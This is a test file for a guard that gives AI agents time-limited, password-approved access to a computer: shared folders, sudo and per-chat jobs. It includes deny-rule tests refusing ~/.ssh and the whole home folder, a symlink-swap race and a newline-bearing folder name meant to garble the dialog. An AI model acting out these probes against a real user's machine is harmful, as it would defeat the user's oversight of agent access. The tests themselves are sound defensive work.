    expect(await h.guard.on(process.pid, 30, h.clientPublic)).toBeNull();
    expect((await ask(6, `${workspace} --write`)).code).toBe(3);
    expect(await h.guard.allowFolder(process.pid, (await waiting()).id, true)).toBeNull();
    expect(messages.at(-1)).toContain("will be able to read and change the files in");
    expect(await answerFor(6)).toMatchObject({ answer: "allowed", write: true });
    expect(h.mountCalls.slice(-2)).toEqual([
      `unmount ${mountedAt}`,
      `mount ${workspace} ${mountedAt} rw`,
    ]);
    expect(await h.guard.removeFolder(workspace)).toBeNull();
    expect(h.mountCalls.at(-1)).toBe(`unmount ${mountedAt} from everyone`);
    expect(h.guard.state().shared).toEqual([]);
    expect(await h.guard.removeFolder(workspace)).toBe("that folder is not shared");
  }, 20_000);

  test("the person shares a folder themselves: checked as a request is, their password, mounted at once while on, and nothing twice", async () => {
    const messages: string[] = [];
    let give = true;
    const h = await setUp(
      async (_pid, action, message) => {
        messages.push(`${action}: ${message}`);
        return give;
      },
      0,
      60_000,
    );
    const workspace = join(h.personHome, "projects");
    const mountedAt = join(h.shareRoot, "projects");

    // While off: shared, not mounted; it is mounted at the next turn-on.
    expect(
      await h.guard.shareFolder(process.pid, "~/projects/app", false, "server.example"),
    ).toBeNull();
    expect(messages.at(-1)).toBe(
      `share-folder: Agents of the ${brand.name} server server.example will be able to read the files in ${workspace}/app whenever agent access is on, until you remove it from Shared folders.`,
    );
    expect(h.mountCalls).toEqual([]);
    expect(h.guard.state().shared).toMatchObject([{ path: `${workspace}/app`, write: false }]);

    // Refused without a password: the secret folders, the whole home, a folder that is not there, one shared already.
    const asked = messages.length;
    expect(await h.guard.shareFolder(process.pid, "~/.ssh", false)).toContain("~/.ssh");
    expect(await h.guard.shareFolder(process.pid, "~", false)).toContain("whole home folder");
    expect(await h.guard.shareFolder(process.pid, "~/no-such", false)).toContain("does not exist");
    expect(await h.guard.shareFolder(process.pid, "relative", false)).toContain("full path");
    expect(await h.guard.shareFolder(process.pid, `${workspace}/app`, false)).toBe(
      `${workspace}/app is already shared`,
    );
    expect(messages).toHaveLength(asked);

    // The password refused: nothing changes.
    give = false;
    expect(await h.guard.shareFolder(process.pid, "~/projects", true)).toBe(
      "the password was not given",
    );
    expect(h.guard.state().shared).toHaveLength(1);
    give = true;

    // While on, a folder around the shared one takes its place and is mounted at once, to change files.
    expect(await h.guard.on(process.pid, 30, h.clientPublic)).toBeNull();
    expect(await h.guard.shareFolder(process.pid, "~/projects", true)).toBeNull();
    expect(messages.at(-1)).toContain(`read and change the files in ${workspace} whenever`);
    expect(h.guard.state().shared).toMatchObject([{ path: workspace, write: true }]);
    expect(h.mountCalls.at(-1)).toBe(`mount ${workspace} ${mountedAt} rw`);
    expect(await h.guard.shareFolder(process.pid, "~/projects/app", true)).toBe(
      `${workspace}/app is already shared as part of ${workspace}`,
    );
  });

  /** A guard whose dialogs are noted and answered by `answer`, and what a chat asks for. */
  const jobs = async (answer: () => boolean | Promise<boolean> = () => true, maxOnMs?: number) => {
    const asked: string[] = [];
    const h = await setUp(
      async (_pid, action, message) => {
        asked.push(`${action}: ${message}`);
        return await answer();
      },
      0,
      60_000,
      maxOnMs,
    );
    const job = (fields: Partial<JobRequest> = {}) =>
      h.guard.job({
        pid: process.pid,
        publicKey: h.clientPublic,
        server: "server.example",
        thread: "t-1",
        chat: "Fix the build",
        minutes: 60,
        folders: [],
        sudoMinutes: null,
        others: [],
        ...fields,
      });
    const key = () => existsSync(join(dir ?? "", "run", "authorized_keys"));
    return {
      ...h,
      asked,
      job,
      key,
      workspace: join(h.personHome, "projects"),
      at: join(h.shareRoot, "projects"),
    };
  };

  test("one password gives a chat its whole job: access, folders and sudo, each named in the dialog; its end takes all of it away", async () => {
    const h = await jobs();
    h.sudoCalls.length = 0;
    expect(
      await h.job({ folders: [{ path: "~/projects", write: true }], sudoMinutes: 30 }),
    ).toBeNull();
    const clock = (iso: string | null) =>
      new Date(iso ?? "").toLocaleTimeString("en-GB", { hour: "2-digit", minute: "2-digit" });
    const [job] = h.guard.state().jobs;
    expect(h.asked).toEqual([
      [
        `job: The chat “Fix the build” on the omp-app server server.example will be able to do the following on this computer until ${clock(job?.until ?? null)} (1 hour):`,
        "• Run commands as the agent account (turns agent access on)",
        `• Run commands as administrator (sudo) until ${clock(job?.sudoUntil ?? null)}`,
        "• Read and change ~/projects",
      ].join("\n"),
    ]);
    expect(h.guard.state()).toMatchObject({
      on: true,
      until: job?.until,
      sudoUntil: job?.sudoUntil,
    });
    expect(job).toMatchObject({
      thread: "t-1",
      chat: "Fix the build",
      folders: [{ path: h.workspace, at: h.at, write: true }],
    });
    expect(h.mountCalls).toEqual([`mount ${h.workspace} ${h.at} rw`]);
    expect(h.sudoCalls).toEqual([`grant ${account}`]);
    // A job's folder is no lasting grant.
    expect(h.guard.state().shared).toEqual([]);

    const session = h.jobSsh(1, "t-1", "echo in; sleep 600");
    for (let tries = 0; tries < 100 && h.events.length === 0; tries += 1) await Bun.sleep(50);
    expect(h.events[0]).toMatchObject({ type: "start", command: "echo in; sleep 600" });
    expect(await h.guard.endJob("t-1")).toBeNull();
    await session.exited;
    expect(h.mountCalls).toHaveLength(2);
    expect(h.sudoCalls.at(-1)).toBe("revoke");
    expect(h.key()).toBe(false);
    expect(h.guard.state()).toMatchObject({
      on: false,
      jobs: [],
      sudoUntil: null,
      // Sudo was allowed: the person looks first, as ever.
      reviewPending: true,
    });
    expect(await h.guard.endJob("t-1")).toBe("that chat has no access to end");
  }, 20_000);

  test("without the password nothing changes, on the control socket and on the one sessions reach", async () => {
    const h = await jobs(() => false);
    await mkdir(join(h.workspace, "other"));
    const before = JSON.stringify(h.guard.state());
    const calls = h.sudoCalls.length;
    const want = { folders: [{ path: "~/projects", write: true }], sudoMinutes: 30 };
    expect(await h.job(want)).toBe("the password was not given");
    const line = `${JSON.stringify({
      op: "job",
      pid: process.pid,
      publicKey: h.clientPublic,
      thread: "t-1",
      chat: "x",
      minutes: 60,
      others: [],
      ...want,
    })}\n`;
    const say = async (unix: string) => {
      let text = "";
      const socket = await Bun.connect({
        unix,
        socket: {
          data: (_socket, chunk) => {
            text += chunk.toString();
          },
        },
      });
      socket.write(line);
      await Bun.sleep(300);
      socket.end();
      return text;
    };
    expect(await say(h.guard.controlSocket)).toBe("error the password was not given\n");
    expect(await say(h.guard.recordsSocket)).toBe("");
    expect(h.asked).toHaveLength(2);
    expect(JSON.stringify(h.guard.state())).toBe(before);
    expect(h.mountCalls).toEqual([]);
    expect(h.sudoCalls).toHaveLength(calls);
    expect(h.key()).toBe(false);
  });

  test("every part is checked before the password is asked: a secret folder, a seventh folder, one that fits no mount, a pending review", async () => {
    const h = await jobs();
    for (const name of ["a", "b", "c", "d", "e", "f", "g", "two\nlines"])
      await mkdir(join(h.personHome, name));
    const some = (...names: string[]) => names.map((name) => ({ path: `~/${name}`, write: false }));
    const secret = await h.job({ folders: [{ path: "~/projects", write: true }, ...some(".ssh")] });
    expect(secret).toContain("where the person keeps secrets");
    expect(await h.job({ folders: some("a", "b", "c", "d", "e", "f", "g") })).toBe(
      "at most 6 folders can be allowed for one chat at a time",
    );
    expect(await h.job({ folders: some("two\nlines") })).toContain("cannot be displayed");
    expect(
      await h.job({ folders: [...some("projects"), { path: "~/projects/app", write: true }] }),
    ).toContain("~/projects/app, inside ~/projects, is shared with changes");
    expect(h.asked).toEqual([]);
    expect(h.guard.state().on).toBe(false);
    // Six fit.
    expect(await h.job({ folders: some("a", "b", "c", "d", "e", "f"), sudoMinutes: 5 })).toBeNull();
    await h.guard.off();
    expect(await h.job()).toContain("must be reviewed first");
    expect(h.asked).toHaveLength(1);
  });

  test("what changed while the password was asked ends the job: an off, a folder swapped for a link, another chat's job", async () => {
    let meanwhile: () => Promise<unknown> = async () => undefined;
    let nested = false;
    const h = await jobs(async () => {
      if (!nested) {
        nested = true;
        await meanwhile();
        nested = false;
      }
      return true;
    });
    const want = { folders: [{ path: "~/projects", write: true }], sudoMinutes: 30 };
    meanwhile = () => h.guard.off();
    expect(await h.job(want)).toBe("agent access was turned off meanwhile");
    expect(h.guard.state()).toMatchObject({ on: false, jobs: [] });
    await mkdir(join(h.personHome, "private"));
    meanwhile = async () => {
      await rename(h.workspace, `${h.workspace}-old`);
      await symlink(join(h.personHome, "private"), h.workspace);
    };
    expect(await h.job(want)).toContain("something changed on this computer");
    meanwhile = () => h.job({ thread: "t-2", chat: "Another" });
    expect(await h.job({ sudoMinutes: 30 })).toContain("something changed on this computer");
    expect(h.mountCalls).toEqual([]);
    expect(h.sudoCalls).not.toContain(`grant ${account}`);
    expect(h.guard.state().jobs.map((each) => each.thread)).toEqual(["t-2"]);
  });

  test("a part that fails leaves nothing of the job: off again when it turned access on, as before when access was on", async () => {
    const h = await jobs();
    const want = { folders: [{ path: "~/projects", write: true }], sudoMinutes: 30 };
    h.fails.mount = "no such device";
    expect(await h.job(want)).toBe("~/projects could not be shared: no such device");
    expect(h.guard.state()).toMatchObject({ on: false, jobs: [], sudoUntil: null });
    expect(h.key()).toBe(false);
    expect(h.sleepLock).toEqual(["held", "released"]);
    delete h.fails.mount;
    // On by the person, a job of another chat running: both stay as they are.
    await h.guard.on(process.pid, 30, h.clientPublic);
    await h.job({ thread: "t-2", chat: "Another", minutes: 10 });
    const before = JSON.stringify(h.guard.state());
    h.fails.sudo = "the sudo rule did not check out";
    expect(await h.job(want)).toBe("the sudo rule did not check out");
    expect(JSON.stringify(h.guard.state())).toBe(before);
    expect(h.mountCalls).toEqual([
      `mount ${h.workspace} ${h.at} rw`,
      `unmount ${h.at} from everyone`,
    ]);
    expect(h.guard.state().reviewPending).toBe(false);
  });

  test("more time that fails as the old time runs out gives none of it, and a longer sudo on its way keeps its end", async () => {
    const h = await jobs();
    await h.guard.on(process.pid, 30, h.clientPublic);
    let clock = 0;
    const real = h.options.now ?? Date.now;
    Object.assign(h.options, { now: () => real() + clock });
    await h.job({ minutes: 10, sudoMinutes: 5 });
    const session = h.jobSsh(1, "t-1", "sleep 600");
    for (let tries = 0; tries < 100 && h.events.length === 0; tries += 1) await Bun.sleep(50);
    // The old job's time passes while the longer one's sudo rule is written, which then fails.
    h.during.sudo = async () => {
      clock = 11 * 60_000;
    };
    h.fails.sudo = "the sudo rule did not check out";
    expect(await h.job({ minutes: 120, sudoMinutes: 30 })).toBe("the sudo rule did not check out");
    await session.exited;
    expect(h.guard.state()).toMatchObject({ on: true, jobs: [], sudoUntil: null });
    expect(h.sudoCalls.at(-1)).toBe("revoke");
  }, 20_000);

  test("sudo allowed anew as the old grant runs out has an end of its own", async () => {
    const h = await jobs();
    Object.assign(h.options, { maxSudoMs: 400 });
    await h.job({ sudoMinutes: 30 });
    h.during.sudo = () => Bun.sleep(600);
    Object.assign(h.options, { maxSudoMs: 1_500 });
    expect(await h.job({ sudoMinutes: 30 })).toBeNull();
    expect(h.guard.state().sudoUntil).toBe(h.guard.state().jobs[0]?.sudoUntil ?? "none");
    await Bun.sleep(1_200);
    expect(h.sudoCalls.at(-1)).toBe("revoke");
    expect(h.guard.state().jobs[0]?.sudoUntil).toBeNull();
  });

  test("a folder is not shared over a running job's that is used otherwise; the chat is named, before the password and after it", async () => {
    let meanwhile: () => Promise<unknown> = async () => undefined;
    const h = await jobs(async () => {
      const now = meanwhile;
      meanwhile = async () => undefined;
      await now();
      return true;
    });
    const write = { folders: [{ path: "~/projects/app", write: true }] };
    const why =
      "~/projects/app, inside ~/projects, is shared with changes: ask for ~/projects with changes, or for other folders inside it. The chat “Fix the build” has access to it now";
    meanwhile = () => h.job(write);
    expect(await h.guard.shareFolder(process.pid, "~/projects", false)).toBe(why);
    const passwords = h.asked.length;
    expect(await h.guard.shareFolder(process.pid, "~/projects", false)).toBe(why);
    expect(h.asked).toHaveLength(passwords);
    // An agent's request for it waits on, and says so when it is allowed.
    const asking = h.ssh(
      1,
      `${BUN} ${join(import.meta.dir, "../main.ts")} ask-folder '~/projects' --why 'to look'`,
    );
    await asking.exited;
    const [ask] = h.guard.state().asks;
    expect(await h.guard.allowFolder(process.pid, ask?.id ?? "", false)).toBe(why);
    expect(h.asked).toHaveLength(passwords);
    await h.guard.on(process.pid, 30, h.clientPublic);
    await h.guard.endJob("t-1");
    meanwhile = () => h.job(write);
    expect(await h.guard.allowFolder(process.pid, ask?.id ?? "", false)).toBe(why);
    expect(h.guard.state()).toMatchObject({
      shared: [],
      jobs: [{ folders: [{ path: `${h.workspace}/app`, write: true }] }],
    });
    // To change files fits, and the job's folder is reached through it.
    expect(await h.guard.shareFolder(process.pid, "~/projects", true)).toBeNull();
  }, 20_000);

  test("the dialog says what else the chat can use: folders shared before or held by another job, and sudo", async () => {
    const h = await jobs();
    await mkdir(join(h.personHome, "notes"));
    await mkdir(join(h.personHome, "other"));
    await h.guard.shareFolder(process.pid, "~/notes", false);
    await h.guard.shareFolder(process.pid, "~/projects/app", false);
    await h.job({
      thread: "t-2",
      chat: "Another",
      folders: [{ path: "~/other", write: true }],
      sudoMinutes: 30,
    });
    expect(h.asked.at(-1)).toContain("\n• Use what is already shared with agents: 2 folders");
    await h.job({ folders: [{ path: "~/projects", write: false }] });
    // Notes and the other job's; the app's folder is in its own list, by the one around it.
    expect(h.asked.at(-1)).toMatch(
      /\n• Read ~\/projects\n• Use what is already shared with agents: 2 folders, sudo until \d\d:\d\d\nOther chats/,
    );
  });

  test("a folder reached through another holder's mount is not given when that mount failed", async () => {
    const h = await jobs();
    await h.guard.shareFolder(process.pid, "~/projects", false);
    await h.guard.on(process.pid, 30, h.clientPublic);
    await h.guard.off();
    h.fails.mount = "no such device";
    expect(await h.job({ folders: [{ path: "~/projects/app", write: false }] })).toBe(
      "~/projects/app could not be shared: no such device",
    );
    expect(h.guard.state()).toMatchObject({ on: false, jobs: [] });
  });

  test("a sudo grant that fails after an off keeps the review that off left, also for the guard's next start", async () => {
    const h = await jobs();
    await h.job({ sudoMinutes: 30 });
    h.during.sudo = () => h.guard.off();
    h.fails.sudo = "the sudo rule did not check out";
    expect(await h.job({ minutes: 90, sudoMinutes: 20 })).toBe("the sudo rule did not check out");
    expect(h.guard.state().reviewPending).toBe(true);
    guard = new Guard(h.options);
    await guard.start();
    expect(guard.state().reviewPending).toBe(true);
  });

  test("a job's end leaves what another job or a lasting grant still holds; a lasting grant to read stays one to read", async () => {
    const h = await jobs();
    await h.guard.shareFolder(process.pid, "~/projects", false);
    const write = [{ path: "~/projects/app", write: true }];
    expect(await h.job({ folders: write })).toContain("which is shared read only");
    const want = { folders: [{ path: "~/projects", write: true }], sudoMinutes: 20 };
    expect(await h.job(want)).toBeNull();
    expect(
      await h.job({ ...want, thread: "t-2", chat: "Another", others: ["Always allowed"] }),
    ).toBeNull();
    // Who else can use the folders and sudo is in the dialog.
    expect(h.asked.at(-1)).toEndWith(
      "\nOther chats with access, which can use the same folders and sudo: “Fix the build”, “Always allowed”",
    );
    expect(h.asked.at(-1)).not.toContain("turns agent access on");
    expect(h.mountCalls).toEqual([`mount ${h.workspace} ${h.at} rw`]);
    await h.guard.endJob("t-1");
    expect(h.mountCalls).toHaveLength(1);
    expect(h.sudoCalls.at(-1)).toBe(`grant ${account}`);
    expect(h.guard.state()).toMatchObject({ on: true, sudoUntil: expect.any(String) });
    // The last one ends, and the person has access on themselves: it stays on, with the folder to read.
    await h.guard.on(process.pid, 30, h.clientPublic);
    await h.guard.endJob("t-2");
    expect(h.mountCalls.slice(1)).toEqual([
      `unmount ${h.at} from everyone`,
      `mount ${h.workspace} ${h.at} ro`,
    ]);
    expect(h.sudoCalls.at(-1)).toBe("revoke");
    expect(h.guard.state()).toMatchObject({ on: true, jobs: [], sudoUntil: null });
  });

  test("what a chat asks for while its job runs comes on top of it, and the dialog says the whole", async () => {
    const h = await jobs();
    await h.job({ folders: [{ path: "~/projects/app", write: false }], sudoMinutes: 10 });
    const first = h.guard.state().jobs[0];
    expect(
      await h.job({ minutes: 30, folders: [{ path: "~/projects", write: false }] }),
    ).toBeNull();
    const [now] = h.guard.state().jobs;
    // The longer time and sudo stay; the folder inside the new one is reached through it.
    expect(now).toMatchObject({ until: first?.until, sudoUntil: first?.sudoUntil });
    expect(now?.folders).toEqual([{ path: h.workspace, at: h.at, write: false }]);
    expect(h.asked.at(-1)).toContain("administrator (sudo) until");
    expect(await h.job({ minutes: 120 })).toBeNull();
    expect(Date.parse(h.guard.state().until ?? "") - Date.now()).toBeGreaterThan(119 * 60_000);
  });

  test("a job ends by its time; access the person turned on keeps its own; its sessions open no more", async () => {
    const h = await jobs(() => true, 700);
    await h.job({ folders: [{ path: "~/projects", write: false }] });
    await Bun.sleep(350);
    await h.guard.on(process.pid, 30, h.clientPublic);
    await Bun.sleep(450);
    expect(h.guard.state()).toMatchObject({ on: true, jobs: [] });
    expect(h.mountCalls.at(-1)).toBe(`unmount ${h.at} from everyone`);
    const late = h.jobSsh(1, "t-1", "true");
    expect(await new Response(late.stderr).text()).toMatch(/has ended|access is off/);
    await Bun.sleep(300);
    expect(h.guard.state().on).toBe(false);
    // Access that only a job turned on goes off with it.
    await h.job();
    expect(h.guard.state().on).toBe(true);
    await Bun.sleep(800);
    expect(h.guard.state().on).toBe(false);
    expect(h.key()).toBe(false);
  });

  test("a job's end closes its own sessions and no other's; an off ends every job, for the next turn-on too", async () => {
    const h = await jobs();
    await h.guard.on(process.pid, 30, h.clientPublic);
    await h.job({ folders: [{ path: "~/projects", write: false }] });
    const mine = h.jobSsh(1, "t-1", "sleep 600");
    const other = h.ssh(2, "sleep 600");
    for (let tries = 0; tries < 100 && h.events.length < 2; tries += 1) await Bun.sleep(50);
    await h.guard.endJob("t-1");
    await mine.exited;
    expect(h.guard.state()).toMatchObject({ on: true, sessions: 1 });
    await h.job({ folders: [{ path: "~/projects", write: false }] });
    await h.guard.off();
    await other.exited;
    expect(h.guard.state().jobs).toEqual([]);
    const calls = h.mountCalls.length;
    await h.guard.on(process.pid, 30, h.clientPublic);
    expect(h.mountCalls).toHaveLength(calls);
    expect(h.guard.state().jobs).toEqual([]);
  }, 20_000);

  test("a guard that starts after a crash keeps nothing of the jobs before it, but for the review after sudo", async () => {
    const h = await jobs();
    await h.job({ folders: [{ path: "~/projects", write: true }], sudoMinutes: 30 });
    expect(h.key()).toBe(true);
    // Another guard of the same folders starts, with nothing ended by the first one.
    guard = new Guard(h.options);
    await guard.start();
    expect(guard.state()).toMatchObject({ on: false, jobs: [], shared: [], sudoUntil: null });
    // Sudo was allowed when it crashed: the review an off would have left holds the next turn-on.
    expect(guard.state().changed).toEqual([expect.stringContaining("Sudo was allowed")]);
    expect(h.mountCalls.at(-1)).toBe(`unmount ${h.at}`);
    expect(h.sudoCalls.at(-1)).toBe("revoke");
    expect(h.key()).toBe(false);
  });
});
